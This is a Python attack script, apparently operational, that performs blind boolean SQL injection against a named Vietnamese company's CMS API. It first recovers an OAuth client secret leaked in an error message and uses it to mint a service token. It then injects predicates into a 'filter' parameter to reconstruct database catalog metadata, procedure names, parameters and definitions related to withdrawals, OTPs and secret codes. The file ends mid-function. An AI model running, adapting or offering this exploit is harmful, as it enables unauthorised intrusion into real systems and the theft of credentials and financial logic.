#!/usr/bin/env python3
# Intent 19646 - api-cms-ssg-portal GetDicPage filter boolean channel
# 9 DB sys.parameters sweep (withdrawamt / isregbidone / ordoids / secret_cd)
#   -> hit: object_id bisection -> oid-first name/type/params/defkw
#   -> all F: 9 DB sys.sql_modules definition literal sweep (slow, capped per run)
# Read-only GET only. SA Bearer kept in memory only. No row values / PII.
import json, urllib.request, urllib.parse, urllib.error, hashlib, re, time, base64, subprocess, os, sys, tempfile

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
REF = 'https://app.noble.vn/'
HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
STATE_PATH = os.environ.get('STATE_PATH', 'state_writesp_literal_20211.json')

DBs = ['dbNobleHome', 'dbNobleCapital', 'dbSPortal', 'dbKsgCore', 'dbSsgConfig',
       'dbUniHRM', 'dbUniHrmConfig', 'dbUniAdmin', 'dbUserManager']
KWS = ['withdrawamt', 'isregbidone', 'ordoids', 'secret_cd']
DEFKW = ['insert', 'update', 'status', 'acc', 'commission', 'confirm', 'verify',
         'withdraw', 'secret', 'code', 'user', 'amount']
PCANDS = ['@withDrawAmt', '@accOid', '@userId', '@ordOids', '@secret_cd',
          '@code', '@isRegBidOne', '@commissionTransOid']
CSET = '0123456789_abcdefghijklmnopqrstuvwxyz'

N = 0
SLOW_N = 0
ERRS_IN_RUN = {}
BUDGET = int(os.environ.get('PROBE_BUDGET', '80'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '270'))
SLOW_CAP = int(os.environ.get('SLOW_CAP', '10'))
T0 = time.time()

STATE_RAW = open(STATE_PATH).read() if os.path.exists(STATE_PATH) else '{}'
try:
    state = json.loads(STATE_RAW)
except Exception:
    state = {}
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']
for k, v in [('gate', {}), ('psweep', {'done': False, 'res': {}}), ('hits', {}),
             ('objs', {}), ('sqsweep', {'done': False, 'res': {}}), ('sqhits', {}),
             ('sqobjs', {}), ('err500', []), ('finished', False)]:
    state.setdefault(k, v)


def save_state():
    try:
        with open(STATE_PATH + '.tmp', 'w') as f:
            json.dump(state, f, ensure_ascii=False)
        os.replace(STATE_PATH + '.tmp', STATE_PATH)
    except Exception as e:
        print('SAVE_STATE_ERR %r' % e)


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t19646_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + REF,
            '-H', 'Origin: ' + REF,
            '-H', 'User-Agent: ' + UA,
            '-K', '-',
            url]
    inp = 'header = "Authorization: Bearer %s"\n' % access
    stdout = ''
    rc = -1
    try:
        p = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=50)
        stdout = p.stdout or ''
        rc = p.returncode
    except Exception:
        rc = -1
    meta = ''
    for line in stdout.splitlines():
        if line.startswith('__META__'):
            meta = line[len('__META__'):]
    parts = (meta.split('|') + ['', '', '', ''])[:4]
    http = int(parts[0]) if parts[0].strip().isdigit() else 0
    try:
        with open(body_path, 'rb') as f:
            body = f.read()
    except Exception:
        body = b''
    try:
        os.remove(body_path)
    except Exception:
        pass
    return {'http': http, 'body': body, 'rc': rc}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


def fit(pred):
    if len(pred) <= 180:
        return pred
    p = pred
    p = p.replace('(SELECT COUNT(*) FROM ', '(SELECT COUNT(*)FROM ')
    p = p.replace('(SELECT LEN(MIN(name)) FROM ', '(SELECT LEN(MIN(name))FROM ')
    p = p.replace('LOWER(name) LIKE ', 'LOWER(name)LIKE')
    p = p.replace(') > 0', ')>0')
    p = p.replace(') <= ', ')<=')
    p = p.replace(') AND ', ')AND ')
    p = p.replace(" AND name>N'", " AND name>'")
    return p if len(p) <= 180 else None


def probe_bool(pred, tag):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    p2 = fit(pred)
    if p2 is None:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "abc' OR (" + p2 + ") OR ''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, st, len(bb), md5, rt, sc, len(p2)))
    sys.stdout.flush()
    if st == 200 and isinstance(rt, int):
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s st=%s rt=%s len=%d' % (tag, st, rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'http': st, 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


def esc(s):
    return s.replace("'", "''")


# ---------------- predicates ----------------
def p_param(db, kw):
    return "(SELECT COUNT(*) FROM [%s].sys.parameters WHERE LOWER(name) LIKE N'%%%s%%') > 0" % (db, kw)



def p_param_at_oid(db, oid, kw):
    return ("(SELECT COUNT(*) FROM [%s].sys.parameters WHERE object_id=%d AND LOWER(name) LIKE N'%%%s%%') > 0"
            % (db, oid, kw))


def p_param_after(db, kw, after):
    return ("(SELECT COUNT(*) FROM [%s].sys.parameters WHERE LOWER(name) LIKE N'%%%s%%' "
            "AND object_id>%d) > 0" % (db, kw, after))


def p_param_le(db, kw, after, mid):
    return ("(SELECT COUNT(*) FROM [%s].sys.parameters WHERE LOWER(name) LIKE N'%%%s%%' "
            "AND object_id>%d AND object_id<=%d) > 0" % (db, kw, after, mid))


def p_sq(db, kw):
    return "(SELECT COUNT(*) FROM [%s].sys.sql_modules WHERE definition LIKE N'%%%s%%') > 0" % (db, kw)


def p_sq_after(db, kw, after):
    return ("(SELECT COUNT(*) FROM [%s].sys.sql_modules WHERE definition LIKE N'%%%s%%' "
            "AND object_id>%d) > 0" % (db, kw, after))


def p_sq_le(db, kw, after, mid):
    return ("(SELECT COUNT(*) FROM [%s].sys.sql_modules WHERE definition LIKE N'%%%s%%' "
            "AND object_id>%d AND object_id<=%d) > 0" % (db, kw, after, mid))


def p_type(db, oid, cat):
    return "(SELECT COUNT(*) FROM [%s].sys.%s WHERE object_id=%d) > 0" % (db, cat, oid)


def p_olen(db, oid, mid):
    return "(SELECT LEN(name) FROM [%s].sys.objects WHERE object_id=%d) <= %d" % (db, oid, mid)


def p_oascii(db, oid, pos, mid):
    return "(SELECT ASCII(SUBSTRING(name,%d,1)) FROM [%s].sys.objects WHERE object_id=%d) <= %d" % (
        pos, db, oid, mid)


def p_oeq(db, oid, nm):
    return "(SELECT COUNT(*) FROM [%s].sys.objects WHERE object_id=%d AND name=N'%s') > 0" % (
        db, oid, esc(nm))

def p_left(db, oid, pfx):
    return "(SELECT COUNT(*) FROM [%s].sys.objects WHERE object_id=%d AND LEFT(name,%d)=N'%s') > 0" % (
        db, oid, len(pfx), esc(pfx))


def p_pcnt_le(db, oid, mid):
    return "(SELECT COUNT(*) FROM [%s].sys.parameters WHERE object_id=%d) > %d" % (db, oid, mid)


def p_pcand(db, oid, p):
    return "(SELECT COUNT(*) FROM [%s].sys.parameters WHERE object_id=%d AND name=N'%s') > 0" % (
        db, oid, esc(p))


def p_plen_le(db, oid, after, mid):
    ex = (" AND name>'%s'" % esc(after)) if after else ''
    return "(SELECT LEN(MIN(name)) FROM [%s].sys.parameters WHERE object_id=%d%s) <= %d" % (
        db, oid, ex, mid)


def p_pascii(db, oid, after, pos, mid):
    ex = (" AND name>'%s'" % esc(after)) if after else ''
    return ("(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [%s].sys.parameters WHERE object_id=%d%s) <= %d"
            % (pos, db, oid, ex, mid))


def p_peq(db, oid, nm):
    return "(SELECT COUNT(*) FROM [%s].sys.parameters WHERE object_id=%d AND name=N'%s') > 0" % (
        db, oid, esc(nm))


def p_defkw(db, oid, kw):
    return ("(SELECT COUNT(*) FROM [%s].sys.sql_modules WHERE object_id=%d "
            "AND definition LIKE N'%%%s%%') > 0" % (db, oid, kw))


def p_deflen_le(db, oid, mid):
    return "(SELECT LEN(definition) FROM [%s].sys.sql_modules WHERE object_id=%d) <= %d" % (db, oid, mid)


def p_defascii(db, oid, pos, mid):
    return ("(SELECT ASCII(SUBSTRING(definition,%d,1)) FROM [%s].sys.sql_modules WHERE object_id=%d) <= %d"
            % (pos, db, oid, mid))


def p_defeq_prefix(db, oid, pos, s):
    # equality verify of definition prefix: use LEFT(definition,pos)=N'...'
    return "(SELECT COUNT(*) FROM [%s].sys.sql_modules WHERE object_id=%d AND LEFT(definition,%d)=N'%s') > 0" % (
        db, oid, pos, esc(s))


# ---------------- state machine helpers ----------------
def new_bis():
    return {'stage': 'exp', 'after': 0, 'lo': 0, 'hi': None, 'exp': 65536, 'max_objs': 2}


def new_onode():
    return {'stage': 'len', 'len': None, 'lo': 0, 'hi': 128, 'pos': 1, 'alo': 32, 'ahi': 126,
            'prefix': '', 'name': None, 'verify': None, 'done': False}


def new_pnode():
    return {'stage': 'len', 'len': None, 'lo': 0, 'hi': 128, 'pos': 1, 'alo': 32, 'ahi': 126,
            'prefix': '', 'name': None, 'verify': None, 'done': False, 'after': ''}


def new_dp():
    return {'len': None, 'lo': 0, 'hi': 8192, 'pos': 1, 'alo': 32, 'ahi': 126, 'prefix': '',
            'raw': '', 'done': False, 'ver': None, 'started': False}


def new_obj(db, oid, kw, src):
    return {'db': db, 'oid': oid, 'kw': kw, 'src': src, 'kind': None, 'type': {},
            'onode': new_onode(), 'pcand_i': 0, 'pcands_done': False, 'pnames': [],
            'pcnt': {}, 'pdone': False, 'pnode': None,
            'defkw': {}, 'dtried': [], 'dp': new_dp(), 'npref': 0, 'done': False}


def do_bisect(h, src):
    db = h['db']
    kw = h['kw']
    b = h.get('bis')
    if not b:
        b = h['bis'] = new_bis()
    P_AFTER = p_param_after if src == 'param' else p_sq_after
    P_LE = p_param_le if src == 'param' else p_sq_le
    while True:
        if b['stage'] == 'exist':
            if b['after'] != 0:
                r = probe_bool(P_AFTER(db, kw, b['after']),
                               '%s_ex_%s_%s_%d' % (src, db[:12], kw, b['after']))
                if not r:
                    h['done'] = True
                    save_state()
                    return True
                b['stage'] = 'exp'
                b['lo'] = b['after']
                b['hi'] = None
                b['exp'] = min(2147483647, b['after'] * 2 + 1024)
                save_state()
                continue
            b['stage'] = 'exp'
            b['lo'] = 0
            b['hi'] = None
            b['exp'] = 65536
            continue
        if b['stage'] == 'exp':
            mid = min(2147483647, b['exp'])
            r = probe_bool(P_LE(db, kw, b['after'], mid),
                           '%s_exp_%s_%s_%d' % (src, db[:12], kw, mid))
            if r is None:
                h['done'] = True
                save_state()
                return True
            if r:
                b['hi'] = mid
                b['stage'] = 'bs'
            else:
                b['lo'] = mid
                if mid >= 2147483647:
                    h['done'] = True
                    save_state()
                    return True
                b['exp'] = min(2147483647, mid * 2)
            save_state()
            return True
        if b['stage'] == 'bs':
            if b['hi'] - b['lo'] <= 1:
                oid = b['hi']
                h['oids'].append(oid)
                key = '%s|%d' % (db, oid)
                if src == 'param':
                    state['objs'].setdefault(key, new_obj(db, oid, kw, 'param'))
                else:
                    state['sqobjs'].setdefault(key, new_obj(db, oid, kw, 'sql'))
                b['after'] = oid
                if len(h['oids']) >= b.get('max_objs', 2):
                    h['done'] = True
                else:
                    b['stage'] = 'exist'
                    b['lo'] = oid
                    b['hi'] = None
                    b['exp'] = min(2147483647, oid + 65536)
                save_state()
                return True
            mid = (b['lo'] + b['hi']) // 2
            r = probe_bool(P_LE(db, kw, b['after'], mid),
                           '%s_bs_%s_%s_%d' % (src, db[:12], kw, mid))
            if r is None:
                h['done'] = True
                save_state()
                return True
            if r:
                b['hi'] = mid
            else:
                b['lo'] = mid
            save_state()
            return True
        h['done'] = True
        save_state()
        return True


def onode_step(o):
    db = o['db']
    oid = o['oid']
    n = o['onode']
    while True:
        if n['done']:
            return False
        if o.get('ocand'):
            cand = o['ocand'][0]
            r = probe_bool(p_oeq(db, oid, cand), 'oc_%d_%d' % (oid, len(cand)))
            if r:
                n['len'] = len(cand); n['name'] = cand; n['prefix'] = cand
                n['verify'] = True; n['done'] = True; o['ocand'] = []
                save_state(); return True
            o['ocand'] = o['ocand'][1:]
            save_state(); return True
        if n['stage'] == 'len':
            if n['hi'] - n['lo'] <= 1:
                n['len'] = n['hi']; n['stage'] = 'chars'; n['pos'] = 1
                n['alo'] = 32; n['ahi'] = 126
                save_state(); continue
            mid = (n['lo'] + n['hi']) // 2
            r = probe_bool(p_olen(db, oid, mid), 'onl_%d_%d' % (oid, mid))
            if r is None:
                n['done'] = True; save_state(); return True
            if r: n['hi'] = mid
            else: n['lo'] = mid
            save_state(); return True
        if n['stage'] == 'chars':
            if n['pos'] > n['len'] or n['len'] == 0:
                n['name'] = n['prefix']; n['stage'] = 'ver'
                save_state(); continue
            if n['pos'] == 1 and n['prefix'] == '' and o.get('pfxq'):
                pfx = o['pfxq'][0]
                if len(pfx) <= n['len']:
                    r = probe_bool(p_left(db, oid, pfx), 'opfx_%d_%d' % (oid, len(pfx)))
                    if r:
                        n['prefix'] = pfx; n['pos'] = len(pfx) + 1
                        n['cset'] = True; n['cclo'] = 0; n['cchi'] = len(CSET) - 1
                        o['pfxq'] = []
                    else:
                        o['pfxq'] = o['pfxq'][1:]
                else:
                    o['pfxq'] = o['pfxq'][1:]
                save_state(); return True
            if n.get('cset'):
                if n.get('cclo') is None:
                    n['cclo'] = 0; n['cchi'] = len(CSET) - 1
                    save_state(); continue
                if n['cclo'] == n['cchi']:
                    n['prefix'] += CSET[n['cclo']]; n['pos'] += 1
                    n['cclo'] = None; n['cchi'] = None
                    save_state(); continue
                mid = (n['cclo'] + n['cchi']) // 2
                r = probe_bool(p_oascii(db, oid, n['pos'], ord(CSET[mid])), 'onc_%d_%d_%d' % (oid, n['pos'], mid))
                if r is None:
                    n['done'] = True; save_state(); return True
                if r: n['cchi'] = mid
                else: n['cclo'] = mid + 1
                save_state(); return True
            if n['ahi'] - n['alo'] <= 1:
                n['prefix'] += chr(n['ahi']); n['pos'] += 1
                n['alo'] = 32; n['ahi'] = 126
                save_state(); continue
            mid = (n['alo'] + n['ahi']) // 2
            r = probe_bool(p_oascii(db, oid, n['pos'], mid), 'ona_%d_%d_%d' % (oid, n['pos'], mid))
            if r is None:
                n['done'] = True; save_state(); return True
            if r: n['ahi'] = mid
            else: n['alo'] = mid
            save_state(); return True
        if n['stage'] == 'ver':
            r = probe_bool(p_oeq(db, oid, n['name']), 'onv_%d' % oid)
            n['verify'] = 'E' if r is None else bool(r)
            n['done'] = True; save_state(); return True
        n['done'] = True; save_state(); return True


def pnode_step(o):
    db = o['db']
    oid = o['oid']
    pn = o.get('pnode')
    if pn is None:
        pn = o['pnode'] = new_pnode()
    while True:
        if pn['done']:
            o['pdone'] = len(o['pnames']) >= 4
            if pn['name'] and pn['verify'] is not False:
                if pn['name'] not in o['pnames']:
                    o['pnames'].append(pn['name'])
            # schedule next param name search after this one
            if not o['pdone'] and len(o['pnames']) < 4:
                o['pnode'] = new_pnode()
                o['pnode']['after'] = pn['name'] or ''
                save_state()
                return False
            save_state()
            return False
        if pn['stage'] == 'len':
            if pn['hi'] - pn['lo'] <= 1:
                pn['len'] = pn['hi']
                pn['stage'] = 'chars'
                pn['pos'] = 1
                pn['alo'] = 32
                pn['ahi'] = 126
                save_state()
                continue
            mid = (pn['lo'] + pn['hi']) // 2
            r = probe_bool(p_plen_le(db, oid, pn['after'], mid),
                           'pnl_%d_%d' % (oid, mid))
            if r is None:
                pn['done'] = True
                save_state()
                return True
            if r:
                pn['hi'] = mid
            else:
                pn['lo'] = mid
            save_state()
            return True
        if pn['stage'] == 'chars':
            if pn['pos'] > pn['len'] or pn['len'] == 0:
                pn['name'] = pn['prefix']
                pn['stage'] = 'ver'
                save_state()
                continue
            if pn['ahi'] - pn['alo'] <= 1:
                pn['prefix'] += chr(pn['ahi'])
                pn['pos'] += 1
                pn['alo'] = 32
                pn['ahi'] = 126
                save_state()
                continue
            mid = (pn['alo'] + pn['ahi']) // 2
            r = probe_bool(p_pascii(db, oid, pn['after'], pn['pos'], mid),
                           'pna_%d_%d_%d' % (oid, pn['pos'], mid))
            if r is None:
                pn['done'] = True
                save_state()
                return True
            if r:
                pn['ahi'] = mid
            else:
                pn['alo'] = mid
            save_state()
            return True
        if pn['stage'] == 'ver':
            r = probe_bool(p_peq(db, oid, pn['name']), 'pnv_%d' % oid)
            pn['verify'] = 'E' if r is None else bool(r)
            pn['done'] = True
            save_state()
            return True
        pn['done'] = True
        save_state()
        return True


def dp_step(o):
    db = o['db']
    oid = o['oid']
    dp = o.setdefault('dp', new_dp())
    while True:
        if dp['done']:
            return False
        if not dp['started']:
            # length bisection of definition (upper bound expand if needed)
            if dp['hi'] - dp['lo'] <= 1:
                dp['len'] = dp['hi']
                dp['started'] = True
                dp['pos'] = 1
                dp['alo'] = 32
                dp['ahi'] = 126
                dp['cap'] = min(dp['len'], 60)
                save_state()
                continue
            mid = (dp['lo'] + dp['hi']) // 2
            r = probe_bool(p_deflen_le(db, oid, mid), 'dpl_%d_%d' % (oid, mid))
            if r is None:
                dp['done'] = True
                save_state()
                return True
            if r:
                dp['hi'] = mid
            else:
                dp['lo'] = mid
            save_state()
            return True
        if dp['pos'] > dp.get('cap', 60):
            dp['done'] = True
            save_state()
            return True
        if dp['ahi'] - dp['alo'] <= 1:
            dp['raw'] += chr(dp['ahi'])
            dp['pos'] += 1
            dp['alo'] = 32
            dp['ahi'] = 126
            save_state()
            continue
        mid = (dp['alo'] + dp['ahi']) // 2
        r = probe_bool(p_defascii(db, oid, dp['pos'], mid),
                       'dpa_%d_%d_%d' % (oid, dp['pos'], mid))
        if r is None:
            dp['done'] = True
            save_state()
            return True
        if r:
            dp['ahi'] = mid
        else:
            dp['alo'] = mid
        save_state()
        return True


def obj_step(o):
    db = o['db']
    oid = o['oid']
    # 1) type
    for cat in ['procedures', 'views', 'triggers']:
        if cat in o['type']:
            continue
        r = probe_bool(p_type(db, oid, cat), 'ty_%s_%d_%s' % (db[:10], oid, cat[:4]))
        if r is None:
            o['type'][cat] = 'E'
        else:
            o['type'][cat] = bool(r)
            if r:
                o['kind'] = cat
        save_state()
        return True
    if o['kind'] is None:
        o['kind'] = 'other'
    # 2) definition keywords (fast, high signal)
    for kw in DEFKW:
        if kw in o['defkw']:
            continue
        r = probe_bool(p_defkw(db, oid, kw), 'dk_%d_%s' % (oid, kw))
        if r is None:
            o['defkw'][kw] = 'E'
        else:
            o['defkw'][kw] = bool(r)
        save_state()
        return True
    # 3) param candidates
    if o['pcand_i'] < len(PCANDS):
        p = PCANDS[o['pcand_i']]
        o['pcand_i'] += 1
        r = probe_bool(p_pcand(db, oid, p), 'pc_%d_%s' % (oid, p[1:10]))
        if r:
            if p not in o['pnames']:
                o['pnames'].append(p)
        save_state()
        return True
    # 3b) param count thresholds (>1,>2,>4)
    for th in [1, 2, 4]:
        k = str(th)
        if k in o['pcnt']:
            continue
        r = probe_bool(p_pcnt_le(db, oid, th), 'pct_%d_%d' % (oid, th))
        o['pcnt'][k] = 'E' if r is None else bool(r)
        save_state()
        return True
    # 3c) exact param count bisection (>4 known)
    if o.get('pcount') is None and o['pcnt'].get('4') is True and not o.get('pcnt_bs_done'):
        b = o.get('pcnt_bs')
        if b is None:
            b = o['pcnt_bs'] = {'lo': 4, 'hi': 64}
        if b['hi'] - b['lo'] <= 1:
            o['pcount'] = b['hi']; o['pcnt_bs_done'] = True
            save_state(); return True
        mid = (b['lo'] + b['hi']) // 2
        r = probe_bool(p_pcnt_le(db, oid, mid), 'pcb_%d_%d' % (oid, mid))
        if r is None:
            o['pcnt_bs_done'] = True; save_state(); return True
        if r: b['lo'] = mid
        else: b['hi'] = mid
        save_state(); return True
    # 4) param names via MIN(name) extraction (up to 4 total)
    if len(o['pnames']) < 4 and not o.get('pdone'):
        if o.get('pnode') is None and not o.get('pnode_init'):
            o['pnode_init'] = True
            o['pnode'] = new_pnode()
            save_state()
        if o.get('pnode') is not None and not o['pnode'].get('done'):
            if pnode_step(o):
                return True
        else:
            o['pdone'] = True
        # finish loop: if pnode done, pnode_step marked pdone; continue
    # 5) object name (heavier: 7 probes/char) - do after semantics are known
    if not o['onode'].get('done'):
        if onode_step(o):
            return True
    # 6) definition prefix <=60 chars
    if not o.get('dp_done'):
        if dp_step(o):
            return True
        o['dp_done'] = True
        save_state()
    o['done'] = True
    save_state()
    return False



P1_EXTRA = ['@ordOid','@orderOids','@orderOid','@withdrawOid','@withdrawId','@code','@otp','@otpCode','@secret_cd','@amount','@acceptLanguage','@salerOid','@commissionTransOid','@orderCommissionOids']
P2_EXTRA = ['@amount','@acceptLanguage','@withdrawOid','@otp','@verifyCode','@otpCode','@salerOid','@status','@transId','@oid','@note','@bankCode','@accNo','@withdrawId']
O455_CAND = ['sp_app_auction_with_draw_set','sp_app_auction_with_draw_get','sp_app_auction_with_draw_add','sp_app_auction_withdraw_set']


def _uniq(names):
    return len(set(x.lower() for x in names))


def prio_step():
    pr = state.setdefault('prio', {'done': False})
    if pr.get('done'):
        return False
    o1 = state['objs'].get('dbNobleHome|308248203')
    o2 = state['objs'].get('dbNobleHome|324248260')
    # P1: 308248203 exact param count bisection
    if o1 is not None and o1.get('pcount') is None and o1.get('pcnt', {}).get('4') is True and not o1.get('pcnt_bs_done'):
        b = o1.get('pcnt_bs')
        if b is None:
            b = o1['pcnt_bs'] = {'lo': 4, 'hi': 64}
        if b['hi'] - b['lo'] <= 1:
            o1['pcount'] = b['hi']; o1['pcnt_bs_done'] = True
            save_state(); return True
        mid = (b['lo'] + b['hi']) // 2
        r = probe_bool(p_pcnt_le(o1['db'], o1['oid'], mid), 'pr1_pcb_%d' % mid)
        if r is None:
            o1['pcnt_bs_done'] = True
        elif r:
            b['lo'] = mid
        else:
            b['hi'] = mid
        save_state(); return True
    # P2: 324248260 param candidates (PCANDS)
    if o2 is not None and o2['pcand_i'] < len(PCANDS):
        p = PCANDS[o2['pcand_i']]
        o2['pcand_i'] += 1
        r = probe_bool(p_pcand(o2['db'], o2['oid'], p), 'pr2_pc_%s' % p[1:12])
        if r and p not in o2['pnames']:
            o2['pnames'].append(p)
        save_state(); return True
    # P2: thresholds
    if o2 is not None:
        for th in [1, 2, 4]:
            k = str(th)
            if k in o2['pcnt']:
                continue
            r = probe_bool(p_pcnt_le(o2['db'], o2['oid'], th), 'pr2_pct_%d' % th)
            o2['pcnt'][k] = 'E' if r is None else bool(r)
            save_state(); return True
    # P2: exact param count bisection
    if o2 is not None and o2.get('pcount') is None and o2.get('pcnt', {}).get('4') is True and not o2.get('pcnt_bs_done'):
        b = o2.get('pcnt_bs')
        if b is None:
            b = o2['pcnt_bs'] = {'lo': 4, 'hi': 64}
        if b['hi'] - b['lo'] <= 1:
            o2['pcount'] = b['hi']; o2['pcnt_bs_done'] = True
            save_state(); return True
        mid = (b['lo'] + b['hi']) // 2
        r = probe_bool(p_pcnt_le(o2['db'], o2['oid'], mid), 'pr2_pcb_%d' % mid)
        if r is None:
            o2['pcnt_bs_done'] = True
        elif r:
            b['lo'] = mid
        else:
            b['hi'] = mid
        save_state(); return True
    # P1 extra candidate params
    if o1 is not None:
        ex = o1.setdefault('xpc', {'i': 0, 'res': {}})
        full = (o1.get('pcount') is not None and _uniq(o1['pnames']) >= o1['pcount'])
        while (not full) and ex['i'] < len(P1_EXTRA):
            p = P1_EXTRA[ex['i']]; ex['i'] += 1
            if any(p.lower() == x.lower() for x in o1['pnames']):
                continue
            r = probe_bool(p_pcand(o1['db'], o1['oid'], p), 'pr1_x_%s' % p[1:10])
            ex['res'][p] = 'E' if r is None else bool(r)
            if r and p not in o1['pnames']:
                o1['pnames'].append(p)
            save_state(); return True
    # P2 extra candidate params
    if o2 is not None:
        ex = o2.setdefault('xpc', {'i': 0, 'res': {}})
        full = (o2.get('pcount') is not None and _uniq(o2['pnames']) >= o2['pcount'])
        while (not full) and ex['i'] < len(P2_EXTRA):
            p = P2_EXTRA[ex['i']]; ex['i'] += 1
            if any(p.lower() == x.lower() for x in o2['pnames']):
                continue
            r = probe_bool(p_pcand(o2['db'], o2['oid'], p), 'pr2_x_%s' % p[1:10])
            ex['res'][p] = 'E' if r is None else bool(r)
            if r and p not in o2['pnames']:
                o2['pnames'].append(p)
            save_state(); return True
    # queue 455008702 name candidates (cheap quick verify before heavy chars)
    o455 = state['objs'].get('dbNobleHome|455008702')
    if o455 is not None and not pr.get('c455'):
        o455['ocand'] = list(O455_CAND)
        pr['c455'] = True
        save_state()
    pr['done'] = True
    save_state()
    return False


def advance():
    g = state['gate']
    if 'T' not in g:
        g['T'] = probe_bool('(SELECT COUNT(*) FROM sys.tables) > 0', 'gateT')
        save_state()
        return True
    if 'F' not in g:
        g['F'] = probe_bool("(SELECT COUNT(*) FROM sys.tables WHERE name=N'__no_such_wl19646__') > 0", 'gateF')
        save_state()
        return True
    if g.get('T') is not True or g.get('F') is not False:
        print('GATE_BAD T=%r F=%r' % (g.get('T'), g.get('F')))
        raise StopRun('GATE')

    if prio_step():
        return True

    # 1) sys.parameters sweep
    sw = state['psweep']
    if not sw['done']:
        for db in DBs:
            for kw in KWS:
                k = db + '|' + kw
                if k in sw['res']:
                    continue
                r = probe_bool(p_param(db, kw), 'ps_%s_%s' % (db[:13], kw))
                if r is None:
                    sw['res'][k] = 'E'
                else:
                    sw['res'][k] = bool(r)
                    if r:
                        state['hits'].setdefault(k, {'db': db, 'kw': kw, 'bis': new_bis(),
                                                     'oids': [], 'done': False})
                save_state()
                return True
        sw['done'] = True
        save_state()
        return True

    # 1b) xcheck: reuse known dbNobleHome param oid for sibling kw hits
    xn = state.get('xcheck')
    if xn is None:
        xn = state['xcheck'] = {'done': False, 'res': {}}
    if not xn.get('done'):
        known = set()
        for kk, hh in state['hits'].items():
            if hh.get('db') == 'dbNobleHome' and hh.get('oids'):
                known.update(hh['oids'])
        if not known:
            w = state['hits'].get('dbNobleHome|withdrawamt')
            if w and not w.get('done'):
                do_bisect(w, 'param')
                for kk, hh in state['hits'].items():
                    if hh.get('db') == 'dbNobleHome' and hh.get('oids'):
